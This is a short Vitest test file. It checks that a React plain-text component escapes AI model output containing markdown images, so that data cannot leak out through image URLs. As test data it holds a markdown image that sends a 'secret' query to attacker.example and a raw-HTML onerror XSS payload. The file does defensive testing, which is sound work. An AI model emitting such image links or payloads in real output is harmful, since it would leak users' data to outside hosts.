import { describe, expect, it } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";
import { createElement } from "react";
import { PlainText, hasUnsafeMarkup } from "@/lib/ui/plain-text";

// AI-31: a model string with a markdown image must render as plain text — no <img>
// with an external src in the DOM. The one plain-text renderer makes React escape it.
describe("AI-31 markdown/HTML image exfiltration", () => {
  it("renders a markdown image as literal text, with no <img> element", () => {
    const evil = "![](https://attacker.example/?q=secret)";
    const html = renderToStaticMarkup(createElement(PlainText, null, evil));
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain("attacker.example"); // shown as text, not fetched
  });

  it("flags markdown-image and raw-HTML markup", () => {
    expect(hasUnsafeMarkup("![](https://x/)")).toBe(true);
    expect(hasUnsafeMarkup("<img src=x onerror=alert(1)>")).toBe(true);
    expect(hasUnsafeMarkup("Billing software, about 40 people")).toBe(false);
  });
});
